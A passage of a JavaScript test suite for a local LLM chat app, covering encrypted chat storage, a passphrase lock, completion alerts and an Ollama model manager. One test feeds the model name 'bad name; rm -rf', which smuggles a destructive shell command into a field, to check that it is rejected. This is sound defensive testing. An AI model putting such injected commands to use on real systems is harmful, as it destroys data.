  assert(alerts.some(message => /storage is full/.test(message) || /could not be saved/.test(message)), JSON.stringify(alerts));
});

// ---- Chat encryption, passphrase lock, alerts and model manager (2.5.0) ----

const rawStores = app => app.run('readRawSnapshot()').then(snapshot => ({ threads: snapshot.threads, messages: snapshot.messages }));
const asText = value => JSON.stringify(value, (_key, item) => item instanceof ArrayBuffer || ArrayBuffer.isView(item) ? Buffer.from(item.buffer || item).toString('latin1') : (item && item.constructor && item.constructor.name === 'ArrayBuffer' ? Buffer.from(new Uint8Array(item)).toString('latin1') : item));

test('messages and thread details are encrypted at rest and still fully usable', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  for (const name of ['autoTitle', 'suggestedFollowUps', 'autoFactCheck', 'learnMemories']) app.window.localStorage.setItem(name, 'false');
  app.window.fetch = async url => String(url).endsWith('/api/chat') ? ndjsonResponse([{ message: { content: 'The launch code is PELICAN-7.' } }, { done: true }]) : Response.json({ models: [], data: [] });
  app.document.getElementById('userInput').value = 'Remember the ZANZIBAR project budget';
  await app.run('sendMessage()');
  await app.run('updateThread(currentThreadId, thread => { thread.name = "Secret roadmap"; thread.systemPrompt = "Be terse about MARMALADE"; })');
  app.run('currentThreadParams = { temperature: 0.3, topP: 0.5, repeatPenalty: 1.2 }; saveThreadParams()');
  await app.run('threadUpdateQueue');
  const raw = await rawStores(app);
  assert.equal(raw.messages.length, 2);
  for (const record of [...raw.messages, ...raw.threads]) {
    assert.equal(record.encrypted, true);
    assert.equal(record.text, undefined); assert.equal(record.name, undefined); assert.equal(record.systemPrompt, undefined);
  }
  const stored = asText(raw);
  for (const secret of ['ZANZIBAR', 'PELICAN', 'Secret roadmap', 'MARMALADE']) assert(!stored.includes(secret), secret + ' is readable in storage');
  assert.deepEqual(Object.keys(raw.messages[0]).sort(), ['ciphertext', 'cryptoId', 'encrypted', 'id', 'iv', 'role', 'threadId', 'timestamp', 'type', 'version']);
  // Everything that reads chats still sees them.
  const messages = normalize(await app.run('getThreadMessages(currentThreadId)'));
  assert.deepEqual(messages.map(message => message.text), ['Remember the ZANZIBAR project budget', 'The launch code is PELICAN-7.']);
  assert.equal(normalize(await app.run('getThreadMessages(currentThreadId, 1)')).length, 1);
  const thread = normalize(await app.run('getThreadRecord(currentThreadId)'));
  assert.equal(thread.name, 'Secret roadmap'); assert.equal(thread.temperature, 0.3); assert.equal(thread.repeatPenalty, 1.2);
  assert.equal(await app.run('getThreadSystemPrompt(currentThreadId)'), 'Be terse about MARMALADE');
  await app.run('loadThreads()');
  assert(app.document.getElementById('threadsList').textContent.includes('Secret roadmap'));
  const found = normalize(await app.run('searchMessages("pelican")'));
  assert.equal(found.length, 1); assert.equal(found[0].threadName, 'Secret roadmap');
  const snapshot = normalize(await app.run('readBackupSnapshot()'));
  assert.equal(snapshot.threads[0].name, 'Secret roadmap'); assert.equal(snapshot.messages[1].text, 'The launch code is PELICAN-7.');
  // A branch copies the conversation into a new encrypted thread.
  await app.run(`branchFromMessage(${messages[1].id})`);
  const branched = normalize(await app.run('getThreadMessages(currentThreadId)'));
  assert.deepEqual(branched.map(message => message.text), messages.map(message => message.text));
  assert.equal(normalize(await app.run('getThreadRecord(currentThreadId)')).name, 'Secret roadmap (branch)');
  assert(!asText(await rawStores(app)).includes('PELICAN'));
  // A record damaged in storage is reported, not thrown.
  await app.run('new Promise(resolve=>{const tx=db.transaction(["messages"],"readwrite");const store=tx.objectStore("messages");store.get(1).onsuccess=e=>{const r=e.target.result;r.cryptoId="tampered";store.put(r);};tx.oncomplete=resolve;})');
  const damaged = normalize(await app.run('getThreadMessages(1)'));
  assert.equal(damaged[0].unreadable, true);
  assert.equal(damaged[1].text, 'The launch code is PELICAN-7.');
});

test('chats written by earlier versions are encrypted once, without loss', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  await app.run(`new Promise(resolve=>{
    const tx=db.transaction(["threads","messages","vault"],"readwrite");
    tx.objectStore("threads").add({id:50,name:"Legacy plans",systemPrompt:"Old prompt",temperature:0.4,created:5});
    for(let i=0;i<230;i++) tx.objectStore("messages").add({threadId:50,role:i%2?"assistant":"user",text:"Legacy message "+i,type:"text",timestamp:i+1,citations:[{url:"https://example.com/"+i}]});
    tx.objectStore("vault").delete("chatsEncrypted");
    tx.oncomplete=resolve;})`);
  assert(asText(await rawStores(app)).includes('Legacy message 7'));
  assert.equal(normalize(await app.run('getThreadMessages(50)')).length, 230, 'plaintext records are readable before migration');
  const migrated = await app.run('migratePlaintextChats()');
  assert.equal(migrated, 231);
  const raw = await rawStores(app);
  assert(raw.messages.every(record => record.encrypted === true) && raw.threads.every(record => record.encrypted === true));
  assert(!asText(raw).includes('Legacy'));
  const messages = normalize(await app.run('getThreadMessages(50)'));
  assert.equal(messages.length, 230);
  assert.equal(messages[229].text, 'Legacy message 229');
  assert.equal(messages[3].citations[0].url, 'https://example.com/3');
  const thread = normalize(await app.run('getThreadRecord(50)'));
  assert.deepEqual([thread.name, thread.systemPrompt, thread.temperature, thread.created], ['Legacy plans', 'Old prompt', 0.4, 5]);
  assert.equal(await app.run('migratePlaintextChats()'), 0, 'the migration runs once');
});

async function seedVault(app) {
  await app.run(`(async()=>{
    await saveMessage({role:"user",text:"Locked message ALBATROSS",type:"text",timestamp:1},1);
    const payload={name:"Private.pdf",type:"pdf",size:10,fullText:"Document fact HERON",chunks:[{text:"Document fact HERON",page:1,lineStart:1,lineEnd:1}],tokenEstimate:5};
    const encrypted=await encryptDocumentPayload(payload,1);
    await new Promise(resolve=>{const tx=db.transaction(["documents"],"readwrite");tx.objectStore("documents").add({threadId:1,contentHash:"h",createdAt:1,...encrypted});tx.oncomplete=resolve;});
    await saveMemoryCandidate({fact:"Prefers the codename IBIS",key:"user:codename"},1,true);
    await setApiKey("tavilyApiKey","tvly-SECRET-KEY");
  })()`);
}
async function readEverything(app) {
  return normalize(await app.run(`(async()=>({
    messages:(await getThreadMessages(1)).map(m=>m.text),
    documents:(await getThreadDocuments(1)).map(d=>d.fullText),
    memories:(await loadAllMemories()).map(m=>m.fact),
    thread:(await getThreadRecord(1)).name
  }))()`));
}
const expectedEverything = { messages: ['Locked message ALBATROSS'], documents: ['Document fact HERON'], memories: ['Prefers the codename IBIS'], thread: 'General' };

test('a passphrase lock leaves no usable key in storage and unlocks only with the passphrase', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  await seedVault(app);
  await assert.rejects(app.run('enablePassphraseLock("short")'), /at least 8 characters/);
  const progress = [];
  app.window.lockProgress = (done, total) => progress.push([done, total]);
  const result = normalize(await app.run('enablePassphraseLock("correct horse battery", lockProgress)'));
  assert.equal(result.skipped, 0);
  assert(progress.length > 0);
  assert.equal(await app.run('vaultRequest("readonly", store => store.get("masterKey"))'), undefined, 'the unwrapped key is gone');
  const lock = normalize(await app.run('vaultRequest("readonly", store => store.get("lock"))'));
  assert.deepEqual([lock.version, lock.kdf, lock.iterations], [1, 'PBKDF2-SHA256', 600000]);
  assert.equal(app.run('vaultLockEnabled'), true);
  assert.deepEqual(await readEverything(app), expectedEverything, 'data is readable in the session that set the lock');
  // A fresh start: no key in memory, so the unlock screen appears and blocks until the passphrase is right.
  app.run('vaultKey = null; Object.keys(apiKeyCache).forEach(name => delete apiKeyCache[name]);');
  let opened = false;
  const opening = app.run('initializeSecretVault()').then(() => { opened = true; });
  await settle();
  assert(app.document.getElementById('lockOverlay').classList.contains('active'));
  assert(app.document.body.classList.contains('vault-locked'));
  await assert.rejects(app.run('sealChatRecord("message", {text:"x"}, MESSAGE_PUBLIC_FIELDS)'), /locked/);
  assert.equal(normalize(await app.run('getThreadMessages(1)'))[0].unreadable, true, 'nothing decrypts while locked');
  app.document.getElementById('unlockPassphrase').value = 'wrong passphrase';
  await app.run('submitUnlock()');
  assert.equal(app.document.getElementById('unlockStatus').textContent, 'That passphrase is not correct.');
  assert.equal(opened, false);
  app.document.getElementById('unlockPassphrase').value = 'correct horse battery';
  await app.run('submitUnlock()');
  await opening;
  assert.equal(opened, true);
  assert(!app.document.getElementById('lockOverlay').classList.contains('active'));
  assert.equal(app.document.getElementById('unlockPassphrase').value, '');
  assert.deepEqual(await readEverything(app), expectedEverything);
  assert.equal(app.run('getApiKey("tavilyApiKey")'), 'tvly-SECRET-KEY');
  assert.equal(app.run('vaultKey.extractable'), false);
  // Changing the passphrase re-wraps the same key.
  await assert.rejects(app.run('changeLockPassphrase("not it", "another long passphrase")'), /not correct/);
  await app.run('changeLockPassphrase("correct horse battery", "another long passphrase")');
  const relocked = normalize(await app.run('vaultRequest("readonly", store => store.get("lock"))'));
  app.window.lockFixture = relocked;
  await assert.rejects(app.run('unwrapVaultKey(lockFixture, "correct horse battery")'), /not correct/);
  assert.equal((await app.run('unwrapVaultKey(lockFixture, "another long passphrase")')).type, 'secret');
  // Removing the lock needs the passphrase and rewrites no data.
  await assert.rejects(app.run('disablePassphraseLock("guess")'), /not correct/);
  await app.run('disablePassphraseLock("another long passphrase")');
  assert.equal(await app.run('vaultRequest("readonly", store => store.get("lock"))'), undefined);
  assert.equal((await app.run('vaultRequest("readonly", store => store.get("masterKey"))')).extractable, false);
  app.run('vaultKey = null');
  await app.run('initializeSecretVault()');
  assert.deepEqual(await readEverything(app), expectedEverything);
});

test('setting a lock is all-or-nothing and refused while a reply is being generated', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  await seedVault(app);
  app.run('beginForegroundRequest()');
  await assert.rejects(app.run('enablePassphraseLock("correct horse battery")'), /current response/);
  app.run('resetComposerForThreadChange()');
  // Make the final write fail part-way through: nothing may change.
  app.run('const realReencrypt = reencryptEverything; reencryptEverything = async (...args) => { const out = await realReencrypt(...args); out.threads.push({ id: 999, created(){} }); return out; };');
  await assert.rejects(app.run('enablePassphraseLock("correct horse battery")'));
  await settle();
  assert.equal(app.run('vaultLockEnabled'), false);
  assert.equal(app.run('lockOperationPending'), false);
  assert.equal(await app.run('vaultRequest("readonly", store => store.get("lock"))'), undefined);
  assert((await app.run('vaultRequest("readonly", store => store.get("masterKey"))')));
  assert.deepEqual(await readEverything(app), expectedEverything);
  app.run('vaultKey = null');
  await app.run('initializeSecretVault()');
  assert.deepEqual(await readEverything(app), expectedEverything, 'the original key still opens everything');
});

test('the lock dialog validates input and reports the outcome', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  app.run('openSettings()');
  assert.equal(app.document.getElementById('lockEnableButton').style.display, '');
  assert.equal(app.document.getElementById('lockNowButton').style.display, 'none');
  app.run('openLockDialog("enable")');
  assert.equal(app.document.getElementById('lockCurrentRow').hidden, true);
  app.document.getElementById('lockNewPassphrase').value = 'a long passphrase';
  app.document.getElementById('lockConfirmPassphrase').value = 'a different one';
  await app.run('runLockDialog()');
  assert.equal(app.document.getElementById('lockDialogStatus').textContent, 'The passphrases do not match.');
  app.document.getElementById('lockConfirmPassphrase').value = 'a long passphrase';
  await app.run('runLockDialog()');
  assert(app.document.getElementById('lockDialogStatus').textContent.startsWith('Lock set.'));
  assert.equal(app.document.getElementById('lockNewPassphrase').value, '');
  app.run('closeLockDialog(); openSettings()');
  assert(app.document.getElementById('lockStatusText').textContent.startsWith('On'));
  assert.equal(app.document.getElementById('lockEnableButton').style.display, 'none');
  assert.equal(app.document.getElementById('autoLockRow').style.display, '');
  app.run('closeSettings(); openLockDialog("disable")');
  assert.equal(app.document.getElementById('lockNewRow').hidden, true);
  app.document.getElementById('lockCurrentPassphrase').value = 'a long passphrase';
  await app.run('runLockDialog()');
  assert.equal(app.document.getElementById('lockDialogStatus').textContent, 'Lock removed.');
  assert.equal(app.run('vaultLockEnabled'), false);
});

test('the screen wake lock is held only while work is running and the setting is on', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const events = [];
  Object.defineProperty(app.window.navigator, 'wakeLock', { configurable: true, value: { request: async type => { events.push('request:' + type); return { release: async () => { events.push('release'); }, addEventListener() {} }; } } });
  app.run('beginForegroundRequest()');
  await settle();
  assert.deepEqual(events, ['request:screen']);
  app.run('beginForegroundRequest()');
  await settle();
  assert.deepEqual(events, ['request:screen'], 'a second request reuses the lock');
  app.run('endForegroundRequest(activeRequestController)');
  await settle();
  assert.deepEqual(events, ['request:screen', 'release']);
  app.window.localStorage.setItem('keepAwake', 'false');
  app.run('beginForegroundRequest()');
  await settle();
  assert.equal(events.length, 2, 'nothing is requested when the setting is off');
  app.run('resetComposerForThreadChange()');
});

test('a background completion alert carries no message text and stays silent in the foreground', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  for (const name of ['autoTitle', 'suggestedFollowUps', 'autoFactCheck', 'learnMemories']) app.window.localStorage.setItem(name, 'false');
  const shown = [];
  class FakeNotification { constructor(title, options) { shown.push({ title, ...options }); } close() {} }
  FakeNotification.permission = 'granted';
  app.window.Notification = FakeNotification;
  app.run('Notification = window.Notification');
  let hidden = false;
  Object.defineProperty(app.document, 'hidden', { configurable: true, get: () => hidden });
  app.document.hasFocus = () => !hidden;
  app.window.fetch = async url => String(url).endsWith('/api/chat') ? ndjsonResponse([{ message: { content: 'Confidential reply about OSPREY' } }, { done: true }]) : Response.json({ models: [], data: [] });
  const send = async () => { app.document.getElementById('userInput').value = 'Confidential question about KESTREL'; await app.run('sendMessage()'); await settle(); };
  await send();
  assert.equal(shown.length, 0, 'off by default');
  app.window.localStorage.setItem('completionAlert', 'true');
  await send();
  assert.equal(shown.length, 0, 'no alert while the app is in front');
  hidden = true;
  await send();
  assert.equal(shown.length, 1);
  assert.equal(shown[0].title, 'PrivateLLMLens');
  assert(/^Your reply is ready/.test(shown[0].body));
  assert(!/OSPREY|KESTREL|General/.test(JSON.stringify(shown[0])));
  assert(app.document.title.startsWith('✓ Reply ready'));
  hidden = false;
  app.document.dispatchEvent(new app.window.Event('visibilitychange'));
  assert.equal(app.document.title, 'PrivateLLMLens');
  // A failure is announced too, and a blocked permission falls back without throwing.
  hidden = true;
  app.window.fetch = async url => String(url).endsWith('/api/chat') ? new Response('', { status: 500 }) : Response.json({ models: [], data: [] });
  await send();
  assert.equal(shown.at(-1).body, 'The request stopped with an error.');
  FakeNotification.permission = 'denied';
  const outcome = normalize(await app.run('announceCompletion({ ok: true, elapsedSeconds: 42 })'));
  assert.deepEqual([outcome.alerted, outcome.notified, outcome.body], [true, false, 'Your reply is ready (42s).']);
});

function ndjsonResponse(lines) {
  const encoder = new TextEncoder();
  return new Response(new ReadableStream({ start(controller) { lines.forEach(line => controller.enqueue(encoder.encode(JSON.stringify(line) + '\n'))); controller.close(); } }));
}

test('the model manager lists, unloads, deletes and downloads Ollama models', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const calls = [];
  let installed = [{ name: 'qwen3:4b', size: 2.6e9, details: { parameter_size: '4.0B', quantization_level: 'Q4_K_M' } }, { name: 'nomic-embed-text:latest', size: 2.7e8, details: {} }];
  let loaded = [{ name: 'qwen3:4b', size_vram: 3.1e9, context_length: 16384, expires_at: new Date(Date.now() + 240000).toISOString() }];
  app.window.fetch = async (url, options = {}) => {
    const path = new URL(String(url)).pathname, body = options.body ? JSON.parse(options.body) : null;
    calls.push({ path, method: options.method || 'GET', body });
    if (path === '/api/tags') return Response.json({ models: installed });
    if (path === '/api/ps') return Response.json({ models: loaded });
    if (path === '/api/version') return Response.json({ version: '0.40.13' });
    if (path === '/api/show') return Response.json({ capabilities: ['completion'] });
    if (path === '/api/generate') { if (body.model.includes('embed')) return Response.json({ error: 'does not support generate' }, { status: 400 }); loaded = loaded.filter(model => model.name !== body.model); return Response.json({ done: true }); }
    if (path === '/api/embed') { loaded = loaded.filter(model => model.name !== body.model); return Response.json({ embeddings: [] }); }
    if (path === '/api/delete') { installed = installed.filter(model => model.name !== body.model); return new Response('', { status: 200 }); }
    if (path === '/api/pull') {
      if (body.model === 'missing:model') return ndjsonResponse([{ status: 'pulling manifest' }, { error: 'pull model manifest: file does not exist' }]);
      installed = [...installed, { name: body.model, size: 1e9, details: {} }];
      return ndjsonResponse([{ status: 'pulling manifest' }, { status: 'pulling aabbccddeeff', digest: 'sha256:aa', total: 1000, completed: 250 }, { status: 'pulling aabbccddeeff', digest: 'sha256:aa', total: 1000, completed: 1000 }, { status: 'verifying sha256 digest' }, { status: 'success' }]);
    }
    return Response.json({ data: [] });
  };
  app.run('openModelManager()');
  await app.run('refreshModelManager()');
  const text = id => app.document.getElementById(id).textContent;
  assert(text('modelManagerStatus').includes('Ollama 0.40.13') && text('modelManagerStatus').includes('2 models'));
  assert(text('loadedModelsList').includes('qwen3:4b') && text('loadedModelsList').includes('16K context') && text('loadedModelsList').includes('unloads in 4 min'));
  assert(text('installedModelsList').includes('Q4_K_M') && text('installedModelsList').includes('nomic-embed-text'));
  await app.run('unloadOllamaModel("qwen3:4b")');
  assert.deepEqual(calls.find(call => call.path === '/api/generate').body, { model: 'qwen3:4b', keep_alive: 0 });
  assert(text('loadedModelsList').includes('Nothing loaded'));
  loaded = [{ name: 'nomic-embed-text:latest', size_vram: 3e8 }];
  await app.run('unloadOllamaModel("nomic-embed-text:latest")');
  assert.deepEqual(calls.find(call => call.path === '/api/embed').body, { model: 'nomic-embed-text:latest', keep_alive: 0, input: '' });
  await app.run('deleteOllamaModel("nomic-embed-text:latest")');
  const deletion = calls.find(call => call.path === '/api/delete');
  assert.deepEqual([deletion.method, deletion.body], ['DELETE', { model: 'nomic-embed-text:latest' }]);
  assert(!text('installedModelsList').includes('nomic-embed-text'));
  // Download with progress, then an error from the registry, then a rejected name.
  app.document.getElementById('modelPullName').value = 'gemma3:1b';
  assert.equal(await app.run('pullOllamaModel()'), true);
  assert.equal(text('modelPullStatus'), 'gemma3:1b is ready to use.');
  assert.equal(app.document.getElementById('modelPullMeter').getAttribute('aria-valuenow'), '100');
  assert(text('installedModelsList').includes('gemma3:1b'));
  assert.equal(app.document.getElementById('modelPullButton').textContent, 'Download');
  app.document.getElementById('modelPullName').value = 'missing:model';
  assert.equal(await app.run('pullOllamaModel()'), false);
  assert(text('modelPullStatus').includes('file does not exist'));
  const pulls = calls.filter(call => call.path === '/api/pull').length;
  app.document.getElementById('modelPullName').value = 'bad name; rm -rf';
  await app.run('pullOllamaModel()');
  assert.equal(calls.filter(call => call.path === '/api/pull').length, pulls, 'an invalid name is never sent');
  assert.equal(app.run('longTaskCount'), 0);
  app.run('closeModelManager()');
  // An unreachable server is stated plainly.
  app.window.fetch = async () => { throw new TypeError('Failed to fetch'); };
  await app.run('refreshModelManager()');
  assert(text('modelManagerStatus').startsWith('Ollama is not reachable'));
});

// ---- Visible progress while waiting (2.5.1) ----

test('every waiting step shows what is happening, any count, and a running clock', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const element = app.document.createElement('div');
  app.window.stageElement = element;
  element.dataset.startedAt = String(Date.now() - 42500);
  app.run('setProcessingLabel(stageElement, "Indexing Report.pdf", "passages 9–16 of 56")');
  assert.equal(element.querySelector('.stage-label').textContent, 'Indexing Report.pdf');
  assert(element.querySelector('.thinking-dots'));
  assert.equal(element.querySelector('.stage-detail').textContent, 'passages 9–16 of 56');
  assert.equal(element.querySelector('.stage-elapsed').textContent, '42s');
  app.run('setProcessingLabel(stageElement, "Thinking")');
  assert.equal(element.querySelector('.stage-detail'), null);
  assert.equal(element.querySelector('.stage-elapsed').textContent, '42s');
  assert.equal(app.run('documentModeBadgeText("retrieval", null, "bm25")'), 'Retrieved passages · keyword search only');
  assert.equal(app.run('documentModeBadgeText("retrieval", null, "hybrid")'), 'Retrieved passages');
  assert.equal(app.run('documentModeBadgeText("direct")'), 'Full document');
  // No hand-built status lines remain that would lack the clock.
  assert(!/placeholder\.innerHTML = `\s*<span>[^<]+<\/span>\s*<span class="thinking-dots">/.test(html));
});

function fakeEmbeddingWorker(app) {
  const workers = [];
  app.window.Worker = class { constructor() { this.sent = []; this.terminated = false; workers.push(this); } postMessage(message) { this.sent.push(message); } terminate() { this.terminated = true; } };
  app.window.URL.createObjectURL = () => 'blob:test';
  app.run('persistDocumentEmbeddingCache = async () => {};');
  return workers;
}
const sampleDocs = () => [{ id: 1, name: 'Zoo.txt', chunks: [{ text: 'Okapi notes. '.repeat(200), lineStart: 1, lineEnd: 1 }, { text: 'Parking permits and catering. '.repeat(120), lineStart: 2, lineEnd: 2 }] }];

test('the search model reports download and indexing progress', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const workers = fakeEmbeddingWorker(app);
  const placeholder = app.document.createElement('div');
  app.document.body.appendChild(placeholder);
  app.window.stagePlaceholder = placeholder; app.window.docs = sampleDocs();
  app.run('beginForegroundRequest()');
  const ranking = app.run('rankDocumentChunksHybrid(docs, "When does the okapi house open?", stagePlaceholder)');
  await settle();
  const worker = workers[0];
  const label = () => placeholder.querySelector('.stage-label')?.textContent;
  const detail = () => placeholder.querySelector('.stage-detail')?.textContent || '';
  const say = data => { worker.onmessage({ data }); };
  say({ type: 'stage', stage: 'library' });
  assert.deepEqual([label(), detail()], ['Getting the search model ready', 'first use on this device']);
  say({ type: 'stage', stage: 'model' });
  app.run('documentEmbeddingLastDraw = 0');
  say({ type: 'progress', file: 'model_quantized.onnx', loaded: 6 * 1048576, total: 24 * 1048576 });
  say({ type: 'progress', file: 'config.json', loaded: 700, total: 700 });
  assert.equal(label(), 'Downloading search model', 'a finished settings file is not the end of the download');
  app.run('documentEmbeddingLastDraw = 0');
  say({ type: 'progress', file: 'tokenizer.json', loaded: 1048576, total: 1048576 });
  app.run('documentEmbeddingLastDraw = 0');
  say({ type: 'progress', file: 'tokenizer.json', loaded: 1048576, total: 1048576 });
  assert.deepEqual([label(), detail()], ['Downloading search model', '7.0 of 25.0 MB']);
  assert.equal(app.document.getElementById('progressFill').style.width, '28%');
  assert.equal(app.document.querySelector('#processingProgress .progress-bar').style.display, 'block');
  say({ type: 'progress', file: 'model_quantized.onnx', loaded: 24 * 1048576, total: 24 * 1048576 });
  assert.equal(label(), 'Starting search model');
  say({ type: 'ready' });
  // Answer each batch and watch the passage count move.
  const seen = [];
  for (let guard = 0; guard < 20; guard++) {
    const request = worker.sent.find(message => !message.answered);
    if (!request) { await settle(); if (!worker.sent.find(message => !message.answered)) break; continue; }
    seen.push(`${label()} | ${detail()}`);
    request.answered = true;
    say({ type: 'result', id: request.id, embeddings: request.texts.map(() => Array.from({ length: 384 }, (_, i) => i === 0 ? 1 : 0)) });
    await settle();
  }
  const result = await ranking;
  assert.equal(result.method, 'hybrid');
  assert(seen.some(line => /^Indexing Zoo\.txt \| passages 1–\d+ of \d+$/.test(line)), JSON.stringify(seen));
  assert.equal(app.run('describeTimeLeft(3)'), '');
  assert.equal(app.run('describeTimeLeft(42)'), 'about 45s left');
  assert.equal(app.run('describeTimeLeft(200)'), 'about 3 min left');
  assert(seen.at(-1).startsWith('Finding the most relevant passages'));
  assert.equal(app.document.querySelector('#processingProgress .progress-bar').style.display, 'none', 'the bar is cleared afterwards');
  app.run('resetComposerForThreadChange()');
});

test('a search model that goes silent falls back to keyword search instead of hanging', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const workers = fakeEmbeddingWorker(app);
  const placeholder = app.document.createElement('div');
  app.document.body.appendChild(placeholder);
  app.window.stagePlaceholder = placeholder;
  app.run('DOCUMENT_EMBEDDING_STALL_MS.loading = 300; DOCUMENT_EMBEDDING_STALL_MS.working = 300; beginForegroundRequest()');
  app.window.docs = sampleDocs();
  const started = Date.now();
  const first = await app.run('rankDocumentChunksHybrid(docs, "okapi", stagePlaceholder)');
  assert(Date.now() - started < 3000);
  assert.deepEqual([first.method, first.fallback], ['bm25', 'timeout']);
  assert(first.items.length > 0, 'keyword results are still returned');
  assert.equal(workers[0].terminated, true);
  assert.equal(placeholder.querySelector('.stage-label').textContent, 'Using keyword search');
  assert.equal(app.run('documentEmbeddingsDisabledForSession'), false, 'one slow start is retried next time');
  // Progress messages keep a slow download alive; silence afterwards still times out.
  app.window.docs = sampleDocs();
  const second = app.run('rankDocumentChunksHybrid(docs, "okapi", stagePlaceholder)');
  await settle();
  for (let i = 0; i < 5; i++) { await new Promise(resolve => setTimeout(resolve, 100)); workers[1].onmessage({ data: { type: 'progress', file: 'model.onnx', loaded: i, total: 10 } }); }
  assert.equal(workers[1].terminated, false, 'activity resets the limit');
  const outcome = await second;
  assert.equal(outcome.fallback, 'timeout');
  assert.equal(app.run('documentEmbeddingsDisabledForSession'), true, 'after two stalls it stops trying for the session');
  app.run('resetComposerForThreadChange()');
});

test('the status line stays until a reasoning model produces visible text', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  for (const name of ['autoTitle', 'suggestedFollowUps', 'autoFactCheck', 'learnMemories']) app.window.localStorage.setItem(name, 'false');
  let push, close;
  const encoder = new TextEncoder();
  const body = new ReadableStream({ start(controller) { push = value => controller.enqueue(encoder.encode(JSON.stringify(value) + '\n')); close = () => controller.close(); } });
  app.window.fetch = async url => String(url).endsWith('/api/chat') ? new Response(body) : Response.json({ models: [], data: [] });
  app.document.getElementById('userInput').value = 'Think hard';
  const sending = app.run('sendMessage()');
  const bubble = () => [...app.document.querySelectorAll('.assistant-message')].pop();
  for (let i = 0; i < 100 && !bubble()?.querySelector('.stage-label'); i++) await settle();
  assert(['Waiting for the model', 'Loading the model'].includes(bubble().querySelector('.stage-label').textContent));
  assert(bubble().querySelector('.stage-elapsed'), 'the clock is present before any token arrives');
  push({ message: { thinking: 'Let me consider' } });
  await settle();
  assert.equal(bubble().querySelector('.stage-label').textContent, 'Reasoning');
  push({ message: { content: '<think>still private' } });
  await settle();
  assert.equal(bubble().querySelector('.stage-label').textContent, 'Reasoning', 'hidden reasoning does not blank the bubble');
  assert(!bubble().textContent.includes('still private'));
  push({ message: { content: '</think>The answer is 42.' } });
  await settle();
  assert.equal(bubble().querySelector('.stage-label'), null);
  assert(bubble().textContent.includes('The answer is 42.'));
  push({ done: true }); close();
  await sending;
  assert.equal(normalize(await app.run('getThreadMessages(currentThreadId)')).at(-1).text, 'The answer is 42.');
});


// ---- Where the model runs, token figures and the waiting line (2.6.0) ----

test('Cancel stays for the whole request after a file has been read', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const bar = app.document.getElementById('processingProgress');
  app.run('beginForegroundRequest()');
  assert.equal(bar.style.display, 'flex');
  app.run('showProgressBar(); updateProgressBar(3, 15); hideProgressBar()');
  assert.equal(bar.style.display, 'flex', 'the bar that holds Cancel is still shown');
  assert.equal(bar.querySelector('.progress-bar').style.display, 'none');
  assert.equal(app.document.getElementById('progressText').textContent, 'Generating response…');
  assert.equal(app.document.getElementById('cancelButton').disabled, false);
  app.run('endForegroundRequest(activeRequestController)');
  assert.equal(bar.style.display, 'none');
  app.run('showProgressBar(); hideProgressBar()');
  assert.equal(bar.style.display, 'none', 'with no request running the bar is hidden as before');
});

test('the app says where the selected model is running, on both layouts', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  let running = [];
  app.window.fetch = async url => String(url).endsWith('/api/ps') ? Response.json({ models: running }) : Response.json({ models: [], data: [] });
  const select = app.document.getElementById('modelSelection');
  const setModel = value => { select.innerHTML = ''; const option = app.document.createElement('option'); option.value = value; option.textContent = value; select.appendChild(option); select.value = value; };
  const info = app.document.getElementById('modelBackendInfo');
  const chip = () => app.document.getElementById('mobileBackendChip');
  setModel('gemma4-e4b-32k:latest');
  await app.run('refreshOllamaRunning()');
  assert.equal(info.textContent, 'Ollama');
  assert(info.title.includes('not loaded yet'));
  running = [{ name: 'gemma4-e4b-32k:latest', size: 5e9, size_vram: 0, context_length: 8192 }];
  await app.run('refreshOllamaRunning()');
  assert.equal(info.textContent, 'Ollama · processor');
  assert(info.title.includes('processor only') && info.title.includes('Context 8K'));
  assert(info.classList.contains('slow'));
  assert.equal(chip().textContent, 'Ollama · processor');
  assert(chip().classList.contains('slow'));
  running = [{ name: 'gemma4-e4b-32k:latest', size: 5e9, size_vram: 5e9 }];
  await app.run('refreshOllamaRunning()');
  assert.equal(info.textContent, 'Ollama · GPU');
  assert(!info.classList.contains('slow'));
  running = [{ name: 'gemma4-e4b-32k:latest', size: 10e9, size_vram: 6e9 }];
  await app.run('refreshOllamaRunning()');
  assert.equal(info.textContent, 'Ollama · 60% GPU');
  // A tag-less name matches Ollama's ":latest" entry.
  setModel('gemma4-e4b-32k');
  app.run('updateModelBackendInfo()');
  assert.equal(info.textContent, 'Ollama · 60% GPU');
  assert.equal(normalize(app.run('describeModelBackend(LLAMA_CPP_MODEL_PREFIX + "gemma4-e4b-gpu")')).short, 'GPU server');
  assert.equal(normalize(app.run('describeModelBackend(LLAMA_CPP_MODEL_PREFIX + "some-model")')).short, 'llama.cpp server');
  assert.equal(normalize(app.run('describeModelBackend(WEBGPU_FAST_VALUE)')).short, 'in this browser');
  // If Ollama cannot be asked, the label makes no claim.
  app.window.fetch = async () => { throw new TypeError('Failed to fetch'); };
  setModel('gemma4-e4b-32k:latest');
  await app.run('refreshOllamaRunning()');
  assert.equal(info.textContent, 'Ollama');
  assert.equal(info.title, 'Runs on Ollama.');
});

test('token counts and speeds reported by the server are shown, saved and remembered', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  for (const name of ['autoTitle', 'suggestedFollowUps', 'autoFactCheck', 'learnMemories']) app.window.localStorage.setItem(name, 'false');
  app.window.fetch = async url => {
    if (!String(url).endsWith('/api/chat')) return Response.json({ models: [], data: [] });
    return ndjsonResponse([{ message: { content: 'The answer.' } }, { done: true, prompt_eval_count: 5012, prompt_eval_duration: 1022.9e9, eval_count: 312, eval_duration: 100.6e9, load_duration: 12.4e9 }]);
  };
  app.document.getElementById('userInput').value = 'A question';
  await app.run('sendMessage()');
  const stats = [...app.document.querySelectorAll('.assistant-message')].pop().querySelector('.token-stats');
